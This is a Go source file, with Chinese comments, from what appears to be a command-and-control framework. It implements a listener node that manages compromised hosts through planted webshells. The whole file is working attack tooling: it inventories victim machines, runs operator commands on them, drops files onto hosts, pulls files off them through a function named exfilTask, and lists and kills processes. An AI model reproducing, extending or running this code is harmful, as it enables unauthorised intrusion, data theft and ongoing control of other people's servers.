package bridge

import (
	"context"
	"encoding/json"
	"fmt"
	"strings"
	"sync"
	"sync/atomic"
	"time"

	"xuantong/sdk/beaconsdk"
	"xuantong/sdk/listenerworker"
	pb "xuantong/sdk/proto"

	"xuantong/webshelllistener/engines"
)

// 本节点能处理的 webshell 任务类型（content 均为纯文本，便于人工核对）。
//
// 与 master 的任务目录对齐（sdk/docs/rpc-spec.md §7.5）：
//
//	0xA1 命令      content = 命令行
//	0xA4 列目录    content = 目录路径（结果同时写目录缓存，格式 [[目录],[文件]]）
//	0xA5 投递文件  content = 数据面地址|拉取凭据|落地文件名|目标目录
//	0xA6 回传文件  content = 数据面地址|推送凭据|目标文件路径
//
// 0xA5/0xA6 的字节流由本节点自己中继（见 relay.go），不要求 webshell 有出站能力。
const (
	TaskExec     = "0xA1"
	TaskDir      = "0xA4"
	TaskDownload = "0xA6" // 从主机回传 → 文件节点（PUSH）
	TaskUpload   = "0xA5" // 从文件节点取件 → 落地主机（PULL + 分片写）
)

// Node 是监听器节点：实现 master 的 Service，并把操作翻译到引擎。
type Node struct {
	store   *Store
	tasks   *TaskLog
	files   *FileNodes
	dataDir string
	public  string

	mu sync.Mutex

	// bootProbed 保证「启动后补探一轮」只跑一次（见 probeOnce）。
	bootProbed atomic.Bool
}

// NewNode 装配节点。
func NewNode(dataDir string) (*Node, error) {
	st, err := OpenStore(dataDir)
	if err != nil {
		return nil, err
	}
	tl, err := OpenTaskLog(dataDir)
	if err != nil {
		return nil, err
	}
	fn, err := OpenFileNodes(dataDir)
	if err != nil {
		return nil, err
	}
	return &Node{store: st, tasks: tl, files: fn, dataDir: dataDir}, nil
}

// Store 暴露台账（供控制台命令使用）。
func (n *Node) Store() *Store { return n.store }

// Files 暴露文件节点路由台账（供控制台命令使用）。
func (n *Node) Files() *FileNodes { return n.files }

// ---------------------------------------------------------------- 主机

func (n *Node) hostMsg(h engines.Host) *pb.HostInfoMsg {
	info := h.Info
	if info == nil {
		info = map[string]string{}
	}
	procLegacy, procJSON, procAt := processCacheOf(info)
	return &pb.HostInfoMsg{
		Id:        h.ID,
		Hostname:  firstNonEmpty(info["hostname"], info["COMPUTERNAME"], info["ComputerName"], info["SERVER_NAME"], info["CurrentUser"]),
		Username:  firstNonEmpty(info["CurrentUser"], info["USERNAME"], info["UserName"]),
		OsVersion: firstNonEmpty(info["OsInfo"], info["OS"]),
		OsType:    osTypeOf(info, &h),
		Cpu:       firstNonEmpty(info["ProcessArch"], info["PROCESSOR_ARCHITECTURE"]),
		// local_ip：主机自己的地址；remote_ip（前端「出口 IP」）：我们实际拨的马地址
		LocalIp:  firstNonEmpty(info["LocalIp"], info["LOCAL_ADDR"], info["SERVER_ADDR"]),
		RemoteIp: remoteIPOf(h.Addr, info),
		CodeType: h.Engine + ":" + h.Cred.Codec,
		// webshell 没有心跳，master 侧统一按 1 秒模拟（凭据 TTL、刷新节奏都由它推导）。
		SleepTime: "1",
		AliveTime: h.LastSeen.Unix(),
		Remark:    h.Remark,
		Online:    h.Online,
		// current_process 是「跑着这段马的进程」（按监听端口反查），对应前端的 PID 行。
		CurrentProcess: info["CurrentProcess"],
		Caps:           capsOf(h),
		// 进程快照只有 0xA2 真跑过才有；没有就如实留 0（master 按 0 判「未知」）。
		Process:     procLegacy,
		ProcessJson: procJSON,
		ProcessAt:   procAt,
	}
}

// capsOf 拼 HostInfoMsg.caps：master 对文件类/进程类任务 fail-closed，
// 只有真能做的才声明（声明了做不了 = 把点不动的入口摆给操作员）。
//
//   - exec / dir / download / upload：0xA1 / 0xA4 / 0xA5 / 0xA6，恒定能力；
//   - file_cred_v1 / file_proto_v2：描述「0xA5/0xA6 下发后能成功」。本节点由
//     监听器代后门完成凭据握手与 v2 帧，只要引擎有分片文件面就如实声明；
//   - proc_list_v2 / proc_kill_v1：0xA2 / 0xAA 靠 ps / wmic / tasklist 采集，
//     经典 ASP（IUSR）会被拒，按 processCapable 判定。
func capsOf(h engines.Host) string {
	caps := []string{"exec", "dir", "download", "upload"}
	for _, c := range engines.CapsOf(h.Engine) {
		if c == engines.CapFileStream {
			caps = append(caps, "file_cred_v1", "file_proto_v2")
		}
	}
	if processCapable(&h) {
		caps = append(caps, "proc_list_v2", "proc_kill_v1")
	}
	return strings.Join(caps, ",")
}

func firstNonEmpty(v ...string) string {
	for _, s := range v {
		if strings.TrimSpace(s) != "" {
			return s
		}
	}
	return ""
}

// ListHosts 返回全部主机（含离线）。
//
// 节点重启后内存里的在线状态是空的（台账里一律先标离线），此时异步补探一轮，
// 让主机列表在下次轮询就带上真实信息——不阻塞本次调用。
func (n *Node) ListHosts(ctx context.Context, req *pb.Empty) (*pb.HostList, error) {
	n.probeOnce()
	list := n.store.List()
	out := &pb.HostList{}
	for _, h := range list {
		out.Hosts = append(out.Hosts, n.hostMsg(h))
	}
	return out, nil
}

// ListHostsPaged 服务端分页（关键字 + 在线状态过滤）。
func (n *Node) ListHostsPaged(ctx context.Context, req *pb.ListHostsReq) (*pb.ListHostsRsp, error) {
	// master 有分页方法就只调分页版：启动补探同样要挂在这里，否则列表一直是
	// 重启前的「离线 + 空字段」。
	n.probeOnce()
	limit := req.GetLimit()
	if limit <= 0 {
		limit = 20
	}
	if limit > 200 {
		limit = 200
	}
	offset := req.GetOffset()
	if offset < 0 {
		offset = 0
	}
	kw := strings.ToLower(strings.TrimSpace(req.GetKeyword()))
	status := strings.ToLower(strings.TrimSpace(req.GetStatus()))

	var filtered []engines.Host
	for _, h := range n.store.List() {
		if status == "online" && !h.Online {
			continue
		}
		if status == "offline" && h.Online {
			continue
		}
		if kw != "" && !matchKeyword(h, kw) {
			continue
		}
		filtered = append(filtered, h)
	}

	resp := &pb.ListHostsRsp{All: int64(len(filtered))}
	for _, h := range filtered {
		if h.Online {
			resp.Online++
		} else {
			resp.Offline++
		}
	}
	resp.Total = int64(len(filtered))
	if offset >= int64(len(filtered)) {
		return resp, nil
	}
	page := filtered[offset:]
	if int64(len(page)) > limit {
		page = page[:limit]
	}
	for _, h := range page {
		resp.Hosts = append(resp.Hosts, n.hostMsg(h))
	}
	return resp, nil
}

func matchKeyword(h engines.Host, kw string) bool {
	fields := []string{h.ID, h.Addr, h.Remark, h.Info["CurrentUser"], h.Info["OsInfo"], h.Info["hostname"]}
	for _, f := range fields {
		if strings.Contains(strings.ToLower(f), kw) {
			return true
		}
	}
	return false
}

// GetHostInfo 单主机详情。
//
// 信息过期（超过 10 分钟）时顺手探一次：master 打开主机页就能看到新填的主机名 /
// IP / PID，不用先跑一条命令。探测要拿该主机的串行锁——若此刻正有任务在跑就跳过，
// 先回缓存，绝不阻塞到 master 的调用超时。
func (n *Node) GetHostInfo(ctx context.Context, req *pb.HostIdReq) (*pb.HostInfoMsg, error) {
	h, ok := n.store.Get(req.GetHostId())
	if !ok {
		// 规范：不存在时返回 nil,nil，由调用方判空
		return nil, nil
	}
	// 信息过期、或刚重启后还标着离线时探一次：主机页打开即完成「补信息 + 探活」。
	if infoStale(h.Info) || !h.Online {
		lock := n.store.HostLock(h.ID)
		if lock.TryLock() {
			defer lock.Unlock()
			pctx, cancel := context.WithTimeout(ctx, 6*time.Second)
			defer cancel()
			if ses, hh, err := n.store.Session(pctx, h.ID); err == nil {
				n.ensureInfo(pctx, h.ID, ses, hh)
				if again, ok := n.store.Get(h.ID); ok {
					h = again
				}
			}
		}
	}
	return n.hostMsg(*h), nil
}

// RemoveHost 移除主机。
func (n *Node) RemoveHost(ctx context.Context, req *pb.HostIdReq) (*pb.Ack, error) {
	n.store.Remove(req.GetHostId())
	return &pb.Ack{Ok: true}, nil
}

// SetHostRemark 修改备注（空串清空）。
func (n *Node) SetHostRemark(ctx context.Context, req *pb.SetHostRemarkReq) (*pb.Ack, error) {
	if !n.store.SetRemark(req.GetHostId(), req.GetRemark()) {
		return &pb.Ack{Ok: false, Message: "主机不存在"}, nil
	}
	return &pb.Ack{Ok: true}, nil
}

// ---------------------------------------------------------------- 任务

// SendCommand 把任务入队并异步执行。
func (n *Node) SendCommand(ctx context.Context, req *pb.SendCommandReq) (*pb.Ack, error) {
	hostID := req.GetHostId()
	h, ok := n.store.Get(hostID)
	if !ok {
		return &pb.Ack{Ok: false, Message: "主机不存在: " + hostID}, nil
	}

	t := &Task{
		ID:       NewID("task"),
		HostID:   hostID,
		Type:     req.GetType(),
		Content:  redactContent(req.GetType(), req.GetContent()),
		raw:      req.GetContent(),
		Username: req.GetOperator(),
		Time:     time.Now().Unix(),
	}
	n.tasks.Append(t) // 先落日志（凭据段已脱敏）

	go n.runTask(h, t)
	return &pb.Ack{Ok: true, TaskId: t.ID}, nil
}

// runTask 串行执行单主机任务。
func (n *Node) runTask(h *engines.Host, t *Task) {
	lock := n.store.HostLock(h.ID)
	lock.Lock()
	defer lock.Unlock()

	// 执行预算按任务类型分级：命令 60s，文件中继 30min。
	ctx, cancel := context.WithTimeout(context.Background(), timeoutFor(t.Type))
	defer cancel()

	result, err := n.translate(ctx, h, t)
	if err != nil {
		n.store.DropSession(h.ID)
		n.store.Touch(h.ID, false, nil)
		n.tasks.SetResult(t.ID, "ERR: "+err.Error())
		return
	}
	// 0x001 已在 translate 里把主机置离线（webshell 无进程可退）；这里不能再
	// 用 Touch(true) 把它翻回在线，否则「下线」等于没执行。
	if t.Type != TaskExit {
		n.store.Touch(h.ID, true, nil)
	}
	n.tasks.SetResult(t.ID, result)
}

// translate 把任务类型翻译成引擎调用。
//
// 任务内容按 master 的任务目录解析（§7.5），不再自己发明格式：0xA5/0xA6 以前
// 这里是「路径 + base64」的本地约定，接不上 master 的文件页。
func (n *Node) translate(ctx context.Context, h *engines.Host, t *Task) (string, error) {
	ses, hh, err := n.store.Session(ctx, h.ID)
	if err != nil {
		return "", err
	}
	// 顺手把主机信息补齐（主机名 / 本地 IP / 运行账户 / PID），失败不影响任务本身
	if hh != nil {
		n.ensureInfo(ctx, h.ID, ses, hh)
	}

	switch t.Type {
	case TaskExec:
		out, err := ses.Exec(ctx, t.raw)
		if err != nil {
			return "", err
		}
		return "命令执行成功!\n" + out, nil

	case TaskDir:
		entries, err := ses.ListDir(ctx, t.raw)
		if err != nil {
			return "", err
		}
		// master 的目录缓存格式是 [[目录项],[文件项]]，每项是一段
		// "name*sizeText*perm" 文本（前端 api/hosts.js 的 parseHostDir 按 '*'
		// 切三段）——不是三列数组，写成数组前端会拿到空名字。
		dirs := []string{}
		files := []string{}
		for _, e := range entries {
			item := e.Name + "*" + formatFileSize(e.Size) + "*" + e.Perm
			if e.IsDir {
				dirs = append(dirs, item)
			} else {
				files = append(files, item)
			}
		}
		b, _ := json.Marshal([][]string{dirs, files})
		n.store.CacheDir(h.ID, t.raw, string(b))
		return "读取成功！", nil

	case TaskUpload:
		return n.deliverTask(ctx, ses, h.ID, t.ID, t.raw)

	case TaskDownload:
		return n.exfilTask(ctx, ses, h.ID, t.raw)

	case TaskProcList:
		return n.taskProcList(ctx, ses, hh)

	case TaskDelete:
		return n.taskDelete(ctx, ses, hh, t.raw)

	case TaskZip:
		return n.taskZip(ctx, ses, hh, t.raw)

	case TaskKill:
		return n.taskKill(ctx, ses, hh, t.raw)

	case TaskRename:
		return n.taskRename(ctx, ses, hh, t.raw)

	case TaskMkdir:
		return n.taskMkdir(ctx, ses, hh, t.raw)

	case TaskExecute:
		return n.taskExecute(ctx, ses, hh, t.raw)

	case TaskExit:
		return n.taskExit(ctx, ses, hh, t.raw)

	case TaskSetSleep:
		return n.taskSetSleep(ctx, ses, hh, t.raw)

	default:
		// 规范要求不因未知类型拒收，这里入队后如实回报「不支持」。
		// 文案与内置后门一致，master 各页面对它已有关联提示。
		// 结构性不可对齐的类型（0xA3 克隆 / 0xA8 插件 / 0xB3 终端 / 0xB4 注入 /
		// 0xB5 转发 / 0xB6-B9 横向与令牌）都落到这里：webshell 没有常驻进程、
		// 没有出站能力、也不能内存加载插件，如实说不支持，不装样子。
		return "", fmt.Errorf("%s（本节点可用：%s/%s/%s/%s/%s/%s/%s/%s/%s/%s/%s）",
			beaconsdk.UnsupportedNotice,
			TaskExec, TaskDir, TaskUpload, TaskDownload, TaskProcList, TaskDelete,
			TaskZip, TaskKill, TaskRename, TaskMkdir, TaskExecute)
	}
}

// formatFileSize 与内置后门的 FormatFileSize 同口径（0 B / 1.00 KB / 2.50 MB）。
// 前端按这个文本自己 parseSizeText，单位必须带空格。
func formatFileSize(size int64) string {
	const unit = 1024
	if size < unit {
		return fmt.Sprintf("%d B", size)
	}
	units := "KMGTPE"
	exp := 0
	div := int64(1)
	for size/div >= unit && exp < len(units) {
		div *= unit
		exp++
	}
	return fmt.Sprintf("%.2f %cB", float64(size)/float64(div), units[exp-1])
}

// GetTaskResults 查询任务结果。
func (n *Node) GetTaskResults(ctx context.Context, req *pb.TaskQueryReq) (*pb.TaskResultList, error) {
	rows, _ := n.tasks.Query(Query{
		HostID:   req.GetHostId(),
		TaskID:   req.GetTaskId(),
		Type:     req.GetType(),
		TimeFrom: req.GetTimeFrom(),
		TimeTo:   req.GetTimeTo(),
		Limit:    req.GetLimit(),
		Offset:   req.GetOffset(),
	})
	out := &pb.TaskResultList{}
	for _, r := range rows {
		out.Results = append(out.Results, &pb.TaskResult{
			Id:       r.ID,
			Type:     r.Type,
			Content:  r.Content,
			Result:   r.Result,
			Time:     r.Time,
			Username: r.Username,
		})
	}
	return out, nil
}

// ClearTaskResults 清空某主机的任务结果。
func (n *Node) ClearTaskResults(ctx context.Context, req *pb.HostIdReq) (*pb.Ack, error) {
	cnt := n.tasks.ClearHost(req.GetHostId())
	return &pb.Ack{Ok: true, Message: fmt.Sprintf("已清空 %d 条", cnt)}, nil
}

// GetFileDir 读目录缓存（缓存由 0xA4 任务或控制台 ls 写入）。
func (n *Node) GetFileDir(ctx context.Context, req *pb.HostDirReq) (*pb.HostDirRsp, error) {
	if v, ok := n.store.GetCachedDir(req.GetHostId(), req.GetPath()); ok {
		return &pb.HostDirRsp{Ok: true, Path: req.GetPath(), Content: v}, nil
	}
	return &pb.HostDirRsp{Ok: false, Path: req.GetPath(), Content: ""}, nil
}

// ModConfig 修改对外地址（webshell 监听器无回连概念，仅记录）。
func (n *Node) ModConfig(ctx context.Context, req *pb.ModConfigReq) (*pb.Ack, error) {
	addr := strings.TrimSpace(req.GetPublicAddr())
	if !strings.Contains(addr, ":") {
		return &pb.Ack{Ok: false, Message: "地址应为 host:port"}, nil
	}
	n.mu.Lock()
	n.public = addr
	n.mu.Unlock()
	return &pb.Ack{Ok: true, Message: "已记录（webshell 监听器不使用回连地址）"}, nil
}

// Stats 供 SDK 上报。
func (n *Node) Stats() listenerworker.Stats {
	return listenerworker.Stats{HostCount: int64(n.store.Count()), TaskCount: int64(n.tasks.Count())}
}
